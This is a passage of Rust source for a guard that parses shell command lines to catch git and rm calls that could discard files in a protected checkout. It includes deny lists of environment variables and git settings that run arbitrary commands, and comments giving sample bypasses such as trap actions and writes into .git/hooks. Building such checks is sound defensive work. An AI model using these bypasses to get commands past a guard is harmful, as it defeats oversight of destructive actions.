                self.out.opaque.push(simple.to_string());
            }
            "cd" | "pushd" | "popd" => {
                // Whether the cd ran, and where CDPATH sent it, is not
                // something this reading knows: the paths after it are
                // unreadable. A literal directory is followed for the
                // protected-checkout rule, which only needs the repo; any
                // other target loses the directory altogether.
                state.cd = true;
                let target = (base(first) == "cd" && words.len() == 2)
                    .then(|| expand_home(&words[1]))
                    .flatten()
                    .filter(|t| !t.starts_with('-') && !t.contains(['$', '`']));
                match target {
                    Some(target) => state.dir = resolve_dir(&target, &state.dir),
                    None => state.lost = true,
                }
            }
            "bash" | "sh" | "zsh" | "dash" | "ksh" => match shell_payload(&words) {
                Payload::Script(payload) => {
                    let (pieces, opaque) = lex(payload);
                    if opaque {
                        self.out.opaque.push(payload.to_string());
                    }
                    // A new shell: its cd does not move this one.
                    self.pieces_from(&pieces, state.clone(), depth + 1);
                }
                // `bash file.sh`: the script is not on the line, and this
                // check reads lines, not files.
                Payload::File => {}
                // `… | bash`, `bash <(…)`, `bash /dev/stdin <<< …`: the
                // script arrives from the line, out of sight.
                Payload::Stdin => self.out.blind = true,
            },
            // `source <(…)`, `. /dev/stdin`: this shell runs a script the
            // line feeds it. A plain file is not read, as for `bash f.sh`.
            "source" | "." => {
                if words[1..].first().is_some_and(|w| reads_stdin(w))
                    || words[1..].iter().any(|w| stdin_redirect(w))
                {
                    self.out.blind = true;
                }
            }
            "eval" => {
                let payload = words[1..].join(" ");
                // `eval "$(ssh-agent -s)"`: the one substitution whose output
                // is known to be variable assignments, spelled literally.
                // Anything else a substitution feeds eval is unreadable.
                if payload == "$" && subs.len() == 1 && ssh_agent(subs[0]) {
                    state.unreadable = true;
                    return;
                }
                let (pieces, opaque) = lex(&payload);
                if opaque {
                    self.out.opaque.push(payload.clone());
                }
                let mut inner = state.clone();
                inner.unreadable = true;
                self.pieces_from(&pieces, inner, depth + 1);
                // eval runs in this shell: a cd inside it moves the rest. A
                // payload that names no cd leaves the directory as it was,
                // so `eval "$(ssh-agent -s)"; git push` stays readable.
                state.unreadable = true;
                if mentions(&payload, &["cd", "pushd", "popd"]) {
                    state.lost = true;
                }
            }
            "xargs" => {
                // The paths arrive on stdin.
                let payload = xargs_command(&words).join(" ");
                let (pieces, opaque) = lex(&payload);
                if opaque {
                    self.out.opaque.push(payload.clone());
                }
                let mut inner = state.clone();
                inner.unreadable = true;
                self.pieces_from(&pieces, inner, depth + 1);
            }
            // `su [user] -c '…'`, `runuser -c '…'`, `script -c '…' log`: a
            // new shell runs the payload, read like `sh -c`.
            "su" | "runuser" | "script" => {
                if let Some(payload) = dash_c_payload(&words) {
                    let (pieces, opaque) = lex(payload);
                    if opaque {
                        self.out.opaque.push(payload.to_string());
                    }
                    self.pieces_from(&pieces, state.clone(), depth + 1);
                }
            }
            // `trap 'rm a.txt' EXIT`: the action runs later in this shell,
            // after whatever `cd` the rest of the line makes (WI-4001
            // bypass 6). It is read like a `sh -c` payload whose relative
            // paths and repo cannot be placed; an absolute path still can.
            "trap" => {
                if let Some(payload) = trap_action(&words) {
                    let (pieces, opaque) = lex(payload);
                    if opaque {
                        self.out.opaque.push(payload.to_string());
                    }
                    let mut inner = state.clone();
                    inner.cd = true;
                    inner.lost = true;
                    self.pieces_from(&pieces, inner, depth + 1);
                }
            }
            "git" => {
                let elsewhere = words
                    .iter()
                    .any(|w| w.starts_with("--git-dir") || w.starts_with("--work-tree"));
                let hidden_dir = git_dir_words(&words)
                    .iter()
                    .any(|d| d.contains(['$', '`']) || expand_home(d).is_none());
                let hidden = simple.contains(['$', '`']) || elsewhere;
                let aliased = self.configured || git_aliased(&words) || git_runs_command(&words);
                self.out.calls.push(GitCall {
                    words,
                    cwd: state.dir.clone(),
                    unreadable: state.unreadable || state.cd || hidden,
                    redirected: self.moved || state.lost || elsewhere || hidden_dir,
                    rm: false,
                    aliased,
                });
            }
            // A plain `rm` deletes the same files `git rm` does (WI-3985's
            // sibling case). Its `-f`/`-r` flags are not relevant: the delete
            // itself is the discard. Each path is resolved on its own, so the
            // directory it was typed from does not decide whose file it is.
            "rm" | "unlink" => {
                let mut paths = Vec::new();
                let mut operands = false;
                for w in &words[1..] {
                    if operands || w == "-" || !w.starts_with('-') {
                        paths.push(w.clone());
                    } else if w == "--" {
                        operands = true;
                    }
                }
                self.out.calls.push(GitCall {
                    words: paths,
                    cwd: state.dir.clone(),
                    // Each path's own readability is judged in `rm_reach`;
                    // this is what holds for all of them.
                    unreadable: state.unreadable || simple.contains('`'),
                    redirected: state.cd,
                    rm: true,
                    aliased: false,
                });
            }
            _ => {}
        }
    }
}

/// Where the walker stands on the line.
#[derive(Clone)]
struct State {
    dir: PathBuf,
    /// Every path named after this point is unreadable: an `eval` or
    /// `xargs` supplies or re-reads them.
    unreadable: bool,
    /// A `cd` ran earlier: a relative path no longer resolves from the
    /// session cwd. An absolute path still reads as itself.
    cd: bool,
    /// A `cd` to a target this reading cannot follow: the directory is no
    /// longer known, so the repo cannot be read from it.
    lost: bool,
}

/// What a shell invocation runs.
enum Payload<'a> {
    /// The `-c` script.
    Script(&'a str),
    /// A script file operand.
    File,
    /// No operand and no `-c`: the script is read from stdin.
    Stdin,
}

/// The script a `sh -c` runs: the first operand when an option cluster
/// contains `c` (`-c`, `-lc`, `-ec`, `-c --`). `-o`/`-O` and the long options
/// that take a value consume it.
fn shell_payload(words: &[String]) -> Payload<'_> {
    let mut args = words.iter().skip(1);
    let mut command = false;
    let mut from_file = false;
    let mut piped = false;
    while let Some(arg) = args.next() {
        if arg == "--" {
            break;
        }
        // A redirection: `bash < script.sh` reads a file, like `bash
        // script.sh`; `2>&1` and `>out` change nothing about the script.
        // `bash < <(…)` and `bash </dev/stdin` read it from the line.
        let redirect = arg.trim_start_matches(|c: char| c.is_ascii_digit());
        if redirect.starts_with(['<', '>']) {
            let mut target = redirect.trim_start_matches(['<', '>', '&']).to_string();
            if matches!(redirect, "<" | ">" | ">>" | "<<<" | "&>" | ">&") {
                target = args.next().cloned().unwrap_or_default();
            }
            if redirect.starts_with('<') && !redirect.starts_with("<<") {
                if reads_stdin(&target) {
                    piped = true;
                } else {
                    from_file = true;
                }
            }
            continue;
        }
        if matches!(
            arg.as_str(),
            "-o" | "+o" | "-O" | "+O" | "--rcfile" | "--init-file"
        ) {
            args.next();
            continue;
        }
        if arg.starts_with("--") {
            continue;
        }
        if arg.starts_with(['-', '+']) && arg.len() > 1 {
            if arg.starts_with('-') && arg.contains('c') {
                command = true;
            }
            continue;
        }
        return if command {
            Payload::Script(arg)
        } else if reads_stdin(arg) || piped {
            Payload::Stdin
        } else {
            Payload::File
        };
    }
    match args.next() {
        Some(arg) if command => Payload::Script(arg),
        Some(arg) if reads_stdin(arg) || piped => Payload::Stdin,
        Some(_) => Payload::File,
        None if piped => Payload::Stdin,
        None if from_file => Payload::File,
        None => Payload::Stdin,
    }
}

/// Whether a git call's subcommand may be an alias (see
/// [`GitCall::aliased`]): a `-c`/`--config-env` that defines an alias of the
/// very subcommand it runs (git ignores an alias that shadows a builtin, so
/// `-c alias.st=status status` is a plain `status`) or sets `include.path`
/// / `includeIf.*`, or a `git config` that sets an alias or include.
fn git_aliased(words: &[String]) -> bool {
    let args = git_args(words);
    let sub = args.first().map(|s| s.to_ascii_lowercase());
    let mut rest = words.iter().skip(1);
    while let Some(arg) = rest.next() {
        let setting = match arg.as_str() {
            "-c" | "--config-env" => rest.next().map(String::as_str),
            _ if arg.starts_with("--config-env=") => arg.strip_prefix("--config-env="),
            _ if arg.starts_with("-c") && arg.len() > 2 && !arg.starts_with("-C") => {
                arg.strip_prefix("-c")
            }
            "-C" => {
                rest.next();
                None
            }
            _ if arg.starts_with('-') => None,
            _ => break,
        };
        let Some(setting) = setting else { continue };
        let key = setting
            .split_once('=')
            .map_or(setting, |(k, _)| k)
            .to_ascii_lowercase();
        if key.starts_with("include.") || key.starts_with("includeif.") {
            return true;
        }
        if let Some(name) = key.strip_prefix("alias.") {
            if sub.as_deref() == Some(name) {
                return true;
            }
        }
    }
    if sub.as_deref() == Some("config") {
        let reads = args.iter().any(|a| {
            matches!(
                a.as_str(),
                "--get"
                    | "--get-all"
                    | "--get-regexp"
                    | "--get-urlmatch"
                    | "--list"
                    | "-l"
                    | "get"
                    | "list"
            )
        });
        let names = args[1..].iter().any(|a| {
            let a = a.to_ascii_lowercase();
            a.starts_with("alias.") || a.starts_with("include.") || a.starts_with("includeif.")
        });
        return names && !reads;
    }
    false
}

/// Environment variables through which git (or the pager it starts) runs
/// a command of the caller's choosing (WI-4001 round 4, blocker 4).
const COMMAND_ENV: &[&str] = &[
    "GIT_EXTERNAL_DIFF",
    "GIT_PAGER",
    "PAGER",
    "GIT_EDITOR",
    "GIT_SEQUENCE_EDITOR",
    "EDITOR",
    "VISUAL",
    "GIT_SSH",
    "GIT_SSH_COMMAND",
    "GIT_ASKPASS",
    "SSH_ASKPASS",
    "GIT_PROXY_COMMAND",
    "GIT_EXEC_PATH",
    "GIT_TEMPLATE_DIR",
    "LESSOPEN",
    "LESSCLOSE",
    "LESS",
    "MORE",
    "LESSEDIT",
    "LESSHISTFILE",
];

/// Whether `name` is a [`COMMAND_ENV`] variable, or one less reads its
/// key bindings from (`LESSKEY`, `LESSKEYIN`, `LESSKEY_CONTENT`, …).
fn command_env_name(name: &str) -> bool {
    COMMAND_ENV.contains(&name) || name.starts_with("LESSKEY")
}

/// Whether `name` is one of the variables through which the environment
/// hands git configuration (`GIT_CONFIG_COUNT`/`_KEY_n`/`_VALUE_n`,
/// `GIT_CONFIG_PARAMETERS`, `GIT_CONFIG`, `GIT_CONFIG_GLOBAL`/`_SYSTEM`).
fn config_env_name(name: &str) -> bool {
    name == "GIT_CONFIG" || name.starts_with("GIT_CONFIG_")
}

/// Whether the assignment `name=value` hands git a command or
/// configuration through the environment: a [`command_env_name`] given
/// anything but a [`harmless_command`], or any [`config_env_name`].
fn unsafe_assignment(name: &str, value: &str) -> bool {
    config_env_name(name)
        || (command_env_name(name) && !harmless_command(value, &name.to_ascii_lowercase()))
}

/// Whether a simple command's words, after quote removal, hand git a
/// command through the environment (WI-4001 round 5, blocker 3). Read are
/// the assignments before the program (and after `env`), and the operands
/// of the builtins that set a variable: `export`, `declare`, `typeset`,
/// `local`, `readonly` (`NAME=value`, a bare `NAME`, whose value comes
/// from elsewhere, or a nameref `-n`), `read NAME` and `printf -v NAME`. A
/// name that is not a literal word (`export $X=…`) may be any of them. A
/// commit message or format string that mentions `EDITOR=vim` is an
/// argument, not an assignment, and sets nothing.
fn env_command(words: &[String], assigns: &[String]) -> bool {
    if assigns
        .iter()
        .filter_map(|w| assignment(w))
        .any(|(name, value)| unsafe_assignment(name, value))
    {
        return true;
    }
    let Some(program) = words.first() else {
        return false;
    };
    let literal = |w: &str| {
        !w.is_empty()
            && !w.starts_with(|c: char| c.is_ascii_digit())
            && w.chars().all(|c| c.is_ascii_alphanumeric() || c == '_')
    };
    let named = |name: &str| !literal(name) || command_env_name(name) || config_env_name(name);
    match program.as_str() {
        "export" | "declare" | "typeset" | "local" | "readonly" => {
            let mut nameref = false;
            for w in &words[1..] {
                if w.starts_with(['-', '+']) && !w.contains('=') {
                    nameref |= w.starts_with('-') && w.contains('n');
                    continue;
                }
                let (name, value) = match w.split_once('=') {
                    Some((n, v)) => (n.strip_suffix('+').unwrap_or(n), Some(v)),
                    None => (w.as_str(), None),
                };
                if !literal(name) {
                    return true;
                }
                match value {
                    // `declare -n R=GIT_PAGER`: R now names the target.
                    Some(v) if nameref => {
                        if named(v) {
                            return true;
                        }
                    }
                    Some(v) => {
                        if unsafe_assignment(name, v) {
                            return true;
                        }
                    }
                    None => {
                        if command_env_name(name) || config_env_name(name) {
                            return true;
                        }
                    }
                }
            }
            false
        }
        "read" | "mapfile" | "readarray" => {
            let mut skip = false;
            words[1..].iter().any(|w| {
                if skip {
                    skip = false;
                    return false;
                }
                if w.starts_with('-') {
                    skip = matches!(w.as_str(), "-d" | "-n" | "-N" | "-p" | "-t" | "-u");
                    return false;
                }
                named(w)
            })
        }
        "printf" => words
            .windows(2)
            .any(|pair| pair[0] == "-v" && named(&pair[1])),
        _ => false,
    }
}

/// Whether `word` (a redirection, or an operand of a program that writes
/// its operands) names git's own config file or hooks directory, whose
/// contents git runs (`printf '[core]\n\tpager=…' >> .git/config`,
/// `cp x .git/hooks/pre-commit`).
fn git_internal_path(word: &str) -> bool {
    let parts: Vec<&str> = word
        .split('/')
        .filter(|p| !p.is_empty() && *p != ".")
        .collect();
    parts
        .windows(2)
        .any(|w| w[0] == ".git" && matches!(w[1], "config" | "hooks" | "info"))
        || parts.last() == Some(&".git")
}

/// Whether a simple command writes into git's config or hooks: a `>`/`>>`
/// redirection to one, or `tee`, `cp`, `mv`, `install`, `ln`, `dd of=`,
/// `sed -i`, `truncate` naming one.
fn writes_git_internals(words: &[String]) -> bool {
    let mut redirect_next = false;
    for w in words {
        if redirect_next {
            redirect_next = false;
            if git_internal_path(w) {
                return true;
            }
            continue;
        }
        let r = w.trim_start_matches(|c: char| c.is_ascii_digit() || c == '&');
        if let Some(target) = r.strip_prefix('>') {
            let target = target.trim_start_matches(['>', '|']);
            if target.is_empty() {
                redirect_next = true;
            } else if !target.starts_with('&') && git_internal_path(target) {
                return true;
            }
        }
    }
    let Some(program) = words.first() else {
        return false;
    };
    let operands: Vec<&String> = words[1..].iter().filter(|w| !w.starts_with('-')).collect();
    match base(program) {
        // The destination is the last operand: `cp .git/config /tmp/c` only
        // reads it.
        "cp" | "mv" | "install" | "ln" | "rsync" => {
            operands.last().is_some_and(|w| git_internal_path(w))
        }
        "tee" | "sed" | "truncate" => operands.iter().any(|w| git_internal_path(w)),
        "dd" => operands
            .iter()
            .any(|w| w.strip_prefix("of=").is_some_and(git_internal_path)),
        _ => false,
    }
}

/// Whether `value` is a literal relative path that stays inside the
/// repository (WI-4404): no leading `/` or `~`, no `..` component, and only
/// plain path characters, so nothing is expanded, split or redirected.
/// Git resolves a relative hooks path from the working tree, so it cannot
/// name a file outside the repository.
fn inside_repo_path(value: &str) -> bool {
    !value.is_empty()
        && !value.starts_with(['/', '~'])
        && value
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '-' | '_' | '/' | '+' | '@'))
        && value.split('/').all(|part| part != "..")
}

/// Whether `value`, given to the setting `key` that names a command, runs
/// nothing but a known-harmless program: empty, `cat`, `true`, `false`,
/// `:`, `less`/`more` with flags that write no file ([`pager_flags`]), or
/// for an ssh setting `ssh` with flags that name no command or config
/// file. No expansion, separator or redirection. A hooks path is harmless
/// as `/dev/null`, or as a relative path inside the repository (WI-4404);
/// the paths git searches for programs never are.
fn harmless_command(value: &str, key: &str) -> bool {
    let key = key.to_ascii_lowercase();
    if key.ends_with("hookspath") {
        return value.is_empty() || value == "/dev/null" || inside_repo_path(value);
    }
    if matches!(
        key.as_str(),
        "git_exec_path" | "git_template_dir" | "lessopen" | "lessclose" | "lessedit"
    ) || key.starts_with("lesskey")
    {
        return value.is_empty();
    }
    if key == "lesshistfile" {
        return matches!(value, "" | "-" | "/dev/null");
    }
    if value.contains(['$', '`', ';', '&', '|', '<', '>', '(', ')', '\n', '\\', '!']) {
        return false;
    }
    let words = shell_words(value);
    if matches!(key.as_str(), "less" | "more") {
        // The options less reads before its command line.
        return pager_flags(&words);
    }
    if key.contains("credential") && key.ends_with("helper") {
        return matches!(value, "" | "store" | "cache");
    }
    let Some(program) = words.first() else {
        return true;
    };
    let ssh = key.contains("ssh");
    match base(program) {
        "cat" | "true" | "false" | ":" => words.len() == 1 || program == "cat",
        "less" | "more" => pager_flags(&words[1..]),
        "ssh" if ssh => words[1..].iter().all(|w| {
            let lower = w.to_ascii_lowercase();
            !lower.contains("command") && !w.starts_with("-F") && !w.starts_with("-E")
        }),
        _ => false,
    }
}

/// Whether `less`/`more` options write nothing and run nothing: flag
/// clusters only, none holding a letter that names an output, log or key
/// file (`-o`, `-O`, `-k`), and no `--log-file`, `--LOG-FILE`,
/// `--lesskey-*` or `+cmd` (WI-4001 round 5, blocker 5: `less -Oa.txt`
/// writes a.txt).
fn pager_flags(words: &[String]) -> bool {
    words.iter().all(|w| {
        if let Some(long) = w.strip_prefix("--") {
            let name = long
                .split_once('=')
                .map_or(long, |p| p.0)
                .to_ascii_lowercase();
            return !name.is_empty() && !name.starts_with("log") && !name.starts_with("lesskey");
        }
        w.strip_prefix('-').is_some_and(|flags| {
            !flags.is_empty()
                && flags.chars().all(|c| c.is_ascii_alphanumeric())
                && !flags.contains(['o', 'O', 'k'])
        })
    })
}

/// Git configuration keys that are safe to set to any value: they change
/// what git shows or records, never which program it runs or what reaches
/// the working tree (WI-4001 round 5, blocker 5). Matched lowercased, as a
/// whole key or (ending in `.`) as a section.
const SAFE_KEYS: &[&str] = &[
    "advice.",
    "color.",
    "column.",
    "user.",
    "author.",
    "committer.",
    "safe.directory",
    "init.defaultbranch",
    "core.quotepath",
    "core.abbrev",
    "core.commentchar",
    "core.commentstring",
    "commit.gpgsign",
    "commit.verbose",
    "commit.status",
    "commit.cleanup",
    "tag.gpgsign",
    "tag.sort",
    "branch.sort",
    "pull.rebase",
    "pull.ff",
    "push.default",
    "push.autosetupremote",
    "push.followtags",
    "fetch.prune",
    "fetch.prunetags",
    "fetch.parallel",
    "status.",
    "log.",
    "format.pretty",
    "blame.",
    "grep.linenumber",
    "grep.column",
    "grep.patterntype",
    "grep.extendedregexp",
    "grep.fullname",
    "diff.noprefix",
    "diff.mnemonicprefix",
    "diff.relative",
    "diff.renames",
    "diff.renamelimit",
    "diff.algorithm",
    "diff.colormoved",
    "diff.colormovedws",
    "diff.context",
    "diff.interhunkcontext",
    "diff.indentheuristic",
    "diff.statgraphwidth",
    "diff.statnamewidth",
    "diff.submodule",
    "diff.ignoresubmodules",
    "diff.suppressblankempty",
    "diff.wserrorhighlight",
    "merge.conflictstyle",
    "merge.stat",
    "merge.log",
    "rebase.autosquash",
    "rebase.stat",
    "rebase.missingcommitscheck",
    "rerere.enabled",
    "gc.auto",
    "gc.autodetach",
    "maintenance.auto",
    "i18n.",
    "credential.username",
];

/// Settings whose value is a command: allowed only when the value is a
/// [`harmless_command`] (`core.pager=cat`, `core.editor=true`).
fn command_setting(key: &str) -> bool {
    matches!(
        key,
        "core.pager"
            | "core.editor"
            | "sequence.editor"
            | "core.sshcommand"
            | "core.hookspath"
            | "credential.helper"
    ) || key.starts_with("pager.")
}

/// A config key spelled as a literal word: no expansion, quote or escape
/// left in it (WI-4001 round 5, blocker 4: `git -c $K=restore`).
fn literal_key(key: &str) -> bool {
    !key.is_empty()
        && key
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '-' | '_' | '/' | ':' | '*'))
}

/// Whether setting git config `key` to `value` (unknown when `None`, as
/// for `--config-env`) can run nothing of the caller's choosing and change
/// no working-tree file: a [`SAFE_KEYS`] key; an `alias.*`, which
/// [`git_aliased`] judges; or a [`command_setting`] given a harmless
/// command. Every other key, and any key that is not a literal word, is
/// not safe: this is an allowlist, so a newly found command-running key is
/// refused without a new rule.
fn safe_setting(key: &str, value: Option<&str>) -> bool {
    if !literal_key(key) {
        return false;
    }
    let key = key.to_ascii_lowercase();
    if key.starts_with("alias.") {
        return true;
    }
    if command_setting(&key) {
        return value.is_some_and(|v| harmless_command(v, &key));
    }
    SAFE_KEYS.iter().any(|safe| {
        if safe.ends_with('.') {
            key.starts_with(safe)
        } else {
            key == *safe
        }
    })
}

/// Whether a git call runs a command of the caller's choosing (WI-4001
/// round 4, blocker 4), which may discard or write anything, like an alias
/// does: a `-c`/`--config-env` that sets a key [`safe_setting`] does not
/// allow, `--exec-path=<dir>`, a `git config` that sets one,
/// `grep -O`/`--open-files-in-pager`, `difftool -x`/`--extcmd`, `rebase
/// -x`/`--exec`, `bisect run` and `submodule foreach`.
fn git_runs_command(words: &[String]) -> bool {
    let mut rest = words.iter().skip(1);
    while let Some(arg) = rest.next() {
        let (setting, from_env) = match arg.as_str() {
            "-c" => (rest.next().map(String::as_str), false),
            // The value comes from an environment variable this reading
            // does not follow.
            "--config-env" => (rest.next().map(String::as_str), true),
            _ if arg.starts_with("--config-env=") => (arg.strip_prefix("--config-env="), true),
            _ if arg.starts_with("--exec-path=") => return true,
            _ if arg.starts_with("-c") && arg.len() > 2 => (arg.strip_prefix("-c"), false),
            "-C" | "--git-dir" | "--work-tree" | "--namespace" => {
                rest.next();
                (None, false)
            }
            _ if arg.starts_with('-') => (None, false),
            _ => break,
        };
        let Some(setting) = setting else { continue };
        let (key, value) = setting.split_once('=').unwrap_or((setting, ""));
        if !safe_setting(key, (!from_env).then_some(value)) {
            return true;
        }
    }
    let args = git_args(words);
    let Some(sub) = args.first().map(String::as_str) else {
        return false;
    };
    let rest = &args[1..];
    // Whether a short option `letter` is in a cluster, stopping at a letter
    // in `valued` that takes the rest as its value; or a long option on
    // the line is a prefix (git's abbreviation) of `long`. Any prefix of one
    // letter or more counts (WI-4001 round 5, blocker 1: `--ex` is `--exec`):
    // an ambiguous one (`rebase --e`) is an error in git, so counting it only
    // refuses a command git refuses too.
    let short = |letter: char, valued: &[char]| {
        rest.iter().take_while(|a| *a != "--").any(|a| {
            a.len() > 1
                && a.starts_with('-')
                && !a.starts_with("--")
                && a[1..]
                    .chars()
                    .take_while(|c| *c == letter || !valued.contains(c))
                    .any(|c| c == letter)
        })
    };
    let long = |name: &str, min: usize| {
        rest.iter().take_while(|a| *a != "--").any(|a| {
            let flag = a.split_once('=').map_or(a.as_str(), |p| p.0);
            flag.len() >= min && name.starts_with(flag)
        })
    };
    match sub {
        "grep" => {
            short('O', &['e', 'f', 'A', 'B', 'C', 'm'])
                || long("--open-files-in-pager", "--o".len())
        }
        "difftool" => short('x', &['t']) || long("--extcmd", "--e".len()),
        "rebase" => short('x', &['s', 'X', 'C']) || long("--exec", "--e".len()),
        "bisect" => rest.first().is_some_and(|a| a == "run"),
        "submodule" => rest.iter().any(|a| a == "foreach"),
        "config" => {
            let reads = rest.iter().any(|a| {
                matches!(
                    a.as_str(),
                    "--get"
                        | "--get-all"
                        | "--get-regexp"
                        | "--get-urlmatch"
                        | "--list"
                        | "-l"
                        | "get"
                        | "list"
                        | "--unset"
                        | "--unset-all"
                        | "unset"
                )
            });
            if reads {
                return false;
            }
            // `git config [--global] [set] <key> <value>`: the key is the
            // first operand. `-f`/`--file`/`--blob`/`--type` take a value.
            let mut operands = Vec::new();
            let mut it = rest.iter();
            while let Some(a) = it.next() {
                if matches!(
                    a.as_str(),
                    "-f" | "--file" | "--blob" | "--type" | "--default"
                ) {
                    it.next();
                } else if !a.starts_with('-') {
                    operands.push(a.as_str());
                }
            }
            if operands.first() == Some(&"set") {
                operands.remove(0);
            }
            match operands.first() {
                Some(key) => !safe_setting(key, Some(operands.get(1).copied().unwrap_or(""))),
                None => false,
            }
        }
        _ => false,
    }
}

/// Whether a substitution's pieces are exactly one literal `ssh-agent` call
/// (`ssh-agent`, `ssh-agent -s`, `/usr/bin/ssh-agent -t 3600`): flags and
/// numbers only, no expansion, no second command.
fn ssh_agent(pieces: &[Piece]) -> bool {
    let [Piece::Cmd(simple)] = pieces else {
        return false;
    };
    if simple.contains(['$', '`', '<', '>', '\\', '\'', '"']) {
        return false;
    }
    let words = shell_words(simple);
    words.first().is_some_and(|w| base(w) == "ssh-agent")
        && words[1..].iter().all(|w| {
            (w.len() > 1 && w.starts_with('-') && w[1..].chars().all(|c| c.is_ascii_alphabetic()))
                || w.chars().all(|c| c.is_ascii_digit())
        })
}

/// The command a `su`, `runuser` or `script` call runs: the value of `-c`
/// (as its own word, attached as `-c'…'`, or at the end of or inside a
/// cluster: `-lc '…'`, `-qc'…'`), or of `--command` / `--session-command`
/// by any unique prefix (`--comm=…`). A cluster stops at the first letter
/// that takes a value, as getopt reads it.
fn dash_c_payload(words: &[String]) -> Option<&str> {
    let program = base(&words[0]);
    // Short options that take a value other than `-c`.
    let valued: &[char] = if program == "script" {
        &['E', 'I', 'O', 'B', 'T', 'm', 'o']
    } else {
        &['s', 'g', 'G', 'w']
    };
    let mut args = words[1..].iter();
    while let Some(arg) = args.next() {
        if arg == "--" {
            return None;
        }
        if let Some(long) = arg.strip_prefix("--") {
            let (name, value) = match long.split_once('=') {
                Some((n, v)) => (n, Some(v)),
                None => (long, None),
            };
            let runs = !name.is_empty()
                && ("command".starts_with(name)
                    || (program != "script"
                        && name.len() > 1
                        && "session-command".starts_with(name)));
            if runs {
                return value.or_else(|| args.next().map(String::as_str));
            }
            continue;
        }
        if arg.len() < 2 || !arg.starts_with('-') {
            continue;
        }
        for (i, letter) in arg.char_indices().skip(1) {
            let rest = &arg[i + letter.len_utf8()..];
            if letter == 'c' {
                return if rest.is_empty() {
                    args.next().map(String::as_str)
                } else {
                    Some(rest)
                };
            }
            if valued.contains(&letter) {
                if rest.is_empty() {
                    args.next();
                }
                break;
            }
        }
    }
    None
}

/// The action `trap` installs: its first operand after any `--`, unless
/// that is `-` (reset) or the call only lists (`-p`, `-l`).
fn trap_action(words: &[String]) -> Option<&str> {
    let mut args = words[1..].iter().map(String::as_str).peekable();
    if args.peek() == Some(&"--") {
        args.next();
    } else if args.peek().is_some_and(|a| a.starts_with('-') && *a != "-") {
        return None;
    }
    args.next().filter(|a| *a != "-" && !a.is_empty())
}

/// Whether `word` holds a brace expansion: a `{` later closed by `}` with a
/// `,` or `..` between them. As a program it is not the word it looks like.
fn brace_expands(word: &str) -> bool {
    word.char_indices()
        .filter(|(_, c)| *c == '{')
        .any(|(i, _)| {
            word[i + 1..].find('}').is_some_and(|end| {
                let inner = &word[i + 1..i + 1 + end];
                inner.contains(',') || inner.contains("..")
            })
        })
}

/// A script operand that is not a file on disk but what the line feeds in:
/// a process substitution (the lexer spells it `/dev/fd/$`), stdin, or a
/// file descriptor.
fn reads_stdin(word: &str) -> bool {
    word == "-"
        || word.starts_with("/dev/fd/")
        || word.starts_with("/proc/self/fd/")
        || matches!(word, "/dev/stdin" | "/proc/self/fd/0")
}

/// A `<` redirection from a process substitution or stdin, attached to its
/// word (`</dev/stdin`).
fn stdin_redirect(word: &str) -> bool {
    let w = word.trim_start_matches(|c: char| c.is_ascii_digit());
    w.starts_with('<') && !w.starts_with("<<") && reads_stdin(w.trim_start_matches('<'))
}

/// A program spelled from `$HOME` (`$HOME/bin/tool`, `${HOME}/bin/tool`),
/// with `$HOME` put in, so it is read as the program it names.
fn home_program(word: &str) -> Option<String> {
    let rest = word
        .strip_prefix("$HOME/")
        .or_else(|| word.strip_prefix("${HOME}/"))?;
    let home = std::env::var("HOME").ok().filter(|h| !h.is_empty())?;
    (!rest.contains(['$', '`'])).then(|| format!("{home}/{rest}"))
}

/// The command `xargs` runs, its own options removed.
fn xargs_command(words: &[String]) -> &[String] {
    let mut i = 1;
    while i < words.len() && words[i].starts_with('-') {
        if matches!(
            words[i].as_str(),
            "-I" | "-n" | "-P" | "-d" | "-L" | "-s" | "-a" | "-E" | "-e"
        ) {
            i += 1;
        }
        i += 1;
    }
    &words[i.min(words.len())..]
}

/// The directories git's `-C` options name.
fn git_dir_words(words: &[String]) -> Vec<&str> {
    let mut out = Vec::new();
    let mut args = words.iter().skip(1);
    while let Some(arg) = args.next() {
        if arg == "-C" {
            if let Some(d) = args.next() {
                out.push(d.as_str());
            }
        } else if let Some(d) = arg.strip_prefix("-C") {
            out.push(d);
        } else if GIT_GLOBAL_SEPARATE_VALUE.contains(&arg.as_str()) {
            args.next();
        } else if !arg.starts_with('-') {
            break;
        }
    }
    out
}

/// A command line as the lexer reads it: simple commands, the bounds of
/// `( … )` subshells, and the commands inside `$(…)`, backticks and `<(…)`.
#[derive(Debug, Clone, PartialEq, Eq)]
enum Piece {
    Cmd(String),
    Open,
    Close,
    Sub(Vec<Piece>),
}

/// How deep parens and substitutions nest before the lexer stops reading and
/// calls the line opaque, so a hostile `((((…` cannot exhaust the stack.
const MAX_NEST: usize = 64;

/// Leading words that open a compound command or negate one. A `(` after
/// only these still opens a subshell.
const RESERVED: &[&str] = &[
    "!", "{", "}", "if", "then", "else", "elif", "while", "until", "do", "time",
];

/// Split `command` into the pieces a shell would run: `;`, `&`, `&&`, `|`,
/// `||`, `|&` and newlines end a command; `(`/`)` bound a subshell; `$(…)`,
/// backticks and process substitutions are read as commands of their own
/// (also inside double quotes), leaving a `$` in the word; heredoc bodies
/// are skipped (an unquoted one holding an expansion is opaque); `#` starts
/// a comment. The bool is true when something could not be read with
/// certainty: an unterminated quote or substitution, a stray `)` (`case`),
/// a `(` inside a word (a function definition or array), or nesting past
/// [`MAX_NEST`].
fn lex(command: &str) -> (Vec<Piece>, bool) {
    let mut lexer = Lexer {
        s: command.chars().collect(),
        i: 0,
        opaque: false,
        heredocs: Vec::new(),
    };
    let pieces = lexer.seq(None, 0);
    (pieces, lexer.opaque)
}

struct Lexer {
    s: Vec<char>,
    i: usize,
    opaque: bool,
    /// Heredocs opened on the current line: delimiter, `<<-`, quoted.
    heredocs: Vec<(String, bool, bool)>,
}

impl Lexer {
    fn peek(&self, n: usize) -> Option<char> {
        self.s.get(self.i + n).copied()
    }

    fn sub(&mut self, end: char, nest: usize, out: &mut Vec<Piece>, cur: &mut String) {
        cur.push('$');
        let inner = self.seq(Some(end), nest + 1);
        out.push(Piece::Sub(inner));
    }

    fn seq(&mut self, end: Option<char>, nest: usize) -> Vec<Piece> {
        let mut out = Vec::new();
        let mut cur = String::new();
        if nest > MAX_NEST {
            self.opaque = true;
            self.i = self.s.len();
            return out;
        }
        while let Some(c) = self.peek(0) {
            if Some(c) == end {
                self.i += 1;
                push_command(&mut out, &mut cur);
                return out;
            }
            self.i += 1;
            match c {
                // A backslash-newline is a line continuation: bash deletes
